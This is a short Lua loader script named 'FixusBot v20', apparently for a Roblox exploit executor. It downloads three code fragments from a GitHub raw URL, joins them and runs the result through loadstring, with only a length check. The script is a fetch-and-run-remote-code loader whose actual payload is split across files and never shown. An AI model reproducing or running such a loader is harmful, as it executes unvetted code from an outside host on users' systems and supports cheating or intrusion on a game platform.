-- FixusBot v20
local b="https://raw.githubusercontent.com/marcelobatizado-commits/VoidSky/main/"
local t={}
for i=0,2 do local x=game:HttpGet(b.."q"..i..".lua") assert(x and #x>20,"p"..i) t[#t+1]=x end
assert(loadstring(table.concat(t)))()
